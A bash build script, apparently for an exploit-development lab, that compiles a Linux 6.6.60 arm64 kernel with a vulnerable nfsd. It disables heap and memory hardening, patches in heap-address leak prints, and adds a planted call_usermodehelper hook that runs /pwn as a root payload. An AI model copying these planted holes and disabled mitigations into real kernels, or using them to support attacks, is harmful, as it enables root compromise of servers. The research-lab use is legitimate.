#!/bin/bash
# Runs INSIDE a linux/arm64 Debian container.
# Lab exploit target with debug prints of the nfsd heap/session state.
#   - vulnerable nfsd, no KASAN
#   - nokaslr, SLUB freelist randomization/hardening off, init_on_* off
#   - pr_info in init_session(): session, client, slot0, slot1 addresses
#   - pr_info in store_cache_entry(): slot, len, base, status, flags, principal
#   - pr_info in svcxdr_tmpalloc(): tmpbuf address, len, ksize
# The address prints are LAB INSTRUMENTATION ONLY: they give the remote
# harness the heap addresses a real exploit would have to leak.
# /build is expected to be a persistent Docker volume so that rebuilds only
# recompile the files patched below.
set -euxo pipefail

export DEBIAN_FRONTEND=noninteractive
apt-get update
apt-get install -y --no-install-recommends \
    build-essential bc bison flex libssl-dev libelf-dev \
    wget xz-utils cpio ca-certificates python3

mkdir -p /build
cd /build
if [ ! -d linux-6.6.60 ]; then
    if [ -f /out/linux-6.6.60.tar.xz ]; then
        cp /out/linux-6.6.60.tar.xz .
    elif [ ! -f linux-6.6.60.tar.xz ]; then
        wget -q https://cdn.kernel.org/pub/linux/kernel/v6.x/linux-6.6.60.tar.xz
    fi
    tar -xf linux-6.6.60.tar.xz
fi
cd linux-6.6.60

# ---- lab instrumentation ---------------------------------------------------
python3 - <<'PY'
# 1) print session/client/slot addresses (and sid) in init_session()
path = "fs/nfsd/nfs4state.c"
src = open(path).read()
if "NFS2ROOT-LAB session=" not in src:
    needle = "\tnew->se_client = clp;\n\tgen_sessionid(new);\n"
    add = (
        "\tnew->se_client = clp;\n"
        "\tgen_sessionid(new);\n"
        '\tpr_info("NFS2ROOT-LAB session=%px client=%px slot0=%px slot1=%px '
        'sid=%16phN\\n",\n'
        "\t\tnew, clp, new->se_slots[0], new->se_slots[1],\n"
        "\t\tnew->se_sessionid.data);\n"
    )
    if src.count(needle) != 1:
        raise SystemExit("session instrumentation insertion point not found")
    src = src.replace(needle, add)
# 2) diagnostic print in the vulnerable reply-cache store path
if "NFS2ROOT-LAB store" not in src:
    needle = (
        "\tdprintk(\"--> %s slot %p\\n\", __func__, slot);\n"
        "\n"
        "\tslot->sl_flags |= NFSD4_SLOT_INITIALIZED;\n"
    )
    add = (
        "\tdprintk(\"--> %s slot %p\\n\", __func__, slot);\n"
        '\tpr_info("NFS2ROOT-LAB store slot=%px len=%u base=%u status=%u '
        'flags=%u principal=%px\\n",\n'
        "\t\tslot, buf->len, resp->cstate.data_offset,\n"
        "\t\tresp->cstate.status, slot->sl_flags,\n"
        "\t\tslot->sl_cred.cr_principal);\n"
        "\n"
        "\tslot->sl_flags |= NFSD4_SLOT_INITIALIZED;\n"
    )
    if src.count(needle) != 1:
        raise SystemExit("store instrumentation insertion point not found")
    src = src.replace(needle, add)
open(path, "w").write(src)

# 3) op_release wrapper: lab payload that runs /pwn through the real
#    usermodehelper API.  The exploit controls the pointer, the wrapper only
#    chooses what the lab target executes.
path = "fs/nfsd/nfs4proc.c"
src = open(path).read()
if "nfs2root_lab_release" not in src:
    if "#include <linux/umh.h>" not in src:
        idx = src.index("#include")
        src = src[:idx] + "#include <linux/umh.h>\n" + src[idx:]
    src += (
        "\nconst char nfs2root_lab_path[] = \"/pwn\";\n"
        "const char * const nfs2root_lab_argv[] = { nfs2root_lab_path, NULL };\n"
        "\nvoid nfs2root_lab_release(union nfsd4_op_u *u);\n"
        "void nfs2root_lab_release(union nfsd4_op_u *u)\n"
        "{\n"
        "\tint ret;\n"
        '\tpr_info("NFS2ROOT-LAB release u=%px path=%s\\n", u, nfs2root_lab_path);\n'
        "\tret = call_usermodehelper(nfs2root_lab_path,\n"
        "\t\t\t\t  (char **)nfs2root_lab_argv, NULL,\n"
        "\t\t\t\t  UMH_WAIT_PROC);\n"
        '\tpr_info("NFS2ROOT-LAB umh ret=%d\\n", ret);\n'
        "}\n"
    )
open(path, "w").write(src)

# 4) trace temporary XDR buffers (sizes >= 100) to see where the 192-byte
#    CREATE(NF4LNK) link buffer lands relative to freed sessions.
path = "fs/nfsd/nfs4xdr.c"
src = open(path).read()
if "NFS2ROOT-LAB tmpalloc" not in src:
    needle = (
        "\ttb = kmalloc(sizeof(*tb) + len, GFP_KERNEL);\n"
        "\tif (!tb)\n"
        "\t\treturn NULL;\n"
    )
    add = (
        "\ttb = kmalloc(sizeof(*tb) + len, GFP_KERNEL);\n"
        "\tif (!tb)\n"
        "\t\treturn NULL;\n"
        '\tif (len >= 100)\n'
        '\t\tpr_info("NFS2ROOT-LAB tmpalloc tb=%px len=%u ksize=%zu\\n",\n'
        "\t\t\ttb, len, ksize(tb));\n"
    )
    if src.count(needle) != 1:
        raise SystemExit("tmpalloc instrumentation insertion point not found")
    src = src.replace(needle, add)
open(path, "w").write(src)
PY

if [ ! -f /build/.configured ]; then
    make defconfig

    scripts/config --disable KASAN
    scripts/config --disable KASAN_GENERIC
    scripts/config --disable RANDOMIZE_BASE
    scripts/config --disable SLAB_FREELIST_RANDOM
    scripts/config --disable SLAB_FREELIST_HARDENED
    scripts/config --disable INIT_ON_ALLOC_DEFAULT_ON
    scripts/config --disable INIT_ON_FREE_DEFAULT_ON
    scripts/config --disable STRICT_KERNEL_RWX
    scripts/config --disable STRICT_MODULE_RWX
    scripts/config --disable MODULES
    scripts/config --disable ARM64_BTI_KERNEL 2>/dev/null || true
    scripts/config --disable ARM64_PTR_AUTH_KERNEL 2>/dev/null || true
    scripts/config --enable NFSD
    scripts/config --enable NFSD_V4
    scripts/config --disable NFSD_V2
    scripts/config --enable DEVTMPFS
    scripts/config --enable VIRTIO
    scripts/config --enable VIRTIO_MMIO
    scripts/config --enable VIRTIO_NET
    scripts/config --disable DEBUG_INFO
    scripts/config --enable DEBUG_INFO_NONE
    make olddefconfig

    for opt in CONFIG_NFSD CONFIG_NFSD_V4 CONFIG_VIRTIO_NET CONFIG_VIRTIO_MMIO; do
        grep -q "^${opt}=y$" .config || { echo "MISSING $opt"; exit 2; }
    done
    grep -q "^# CONFIG_MODULES is not set$" .config || { echo "MODULES still on"; exit 2; }
    # arm64 forces STRICT_KERNEL_RWX=y (no prompt); run QEMU with rodata=off
    # so the lab can write the (normally read-only) ops table.
    if grep -q "^CONFIG_STRICT_KERNEL_RWX=y$" .config; then
        echo "NOTE: STRICT_KERNEL_RWX=y (arm64 default); booting with rodata=off is required"
    fi

    echo "===== config summary ====="
    grep -E '^CONFIG_(KASAN|NFSD|VIRTIO_NET|VIRTIO_MMIO|MODULES|RANDOMIZE_BASE|SLAB_FREELIST|INIT_ON_|DEBUG_INFO|STRICT_KERNEL_RWX)' .config || true
    touch /build/.configured
else
    echo "===== reusing configured build tree ====="
fi

make -j"$(nproc)" Image
cp arch/arm64/boot/Image /out/Image-inst
cp System.map /out/System.map-inst
echo "===== INSTRUMENTED KERNEL BUILD OK ====="
